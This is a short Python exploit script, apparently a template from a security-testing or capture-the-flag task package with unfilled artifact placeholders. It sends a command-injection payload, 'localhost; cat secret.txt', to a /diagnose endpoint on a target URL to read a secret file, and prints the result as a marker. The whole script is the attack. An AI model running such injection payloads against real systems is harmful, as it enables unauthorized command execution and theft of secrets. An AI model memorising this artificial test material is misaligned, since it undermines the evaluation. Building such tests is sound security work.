#!/usr/bin/env python3
{{artifact:transport}}

{{artifact:lines}}

import json
import os


def main():
    response = post_json(
        os.environ["TARGET_URL"],
        "/diagnose",
        {"target": "localhost; cat secret.txt"},
    )
    print(json.dumps({"marker": last_nonempty_line(response.get("output", ""))}))


if __name__ == "__main__":
    main()
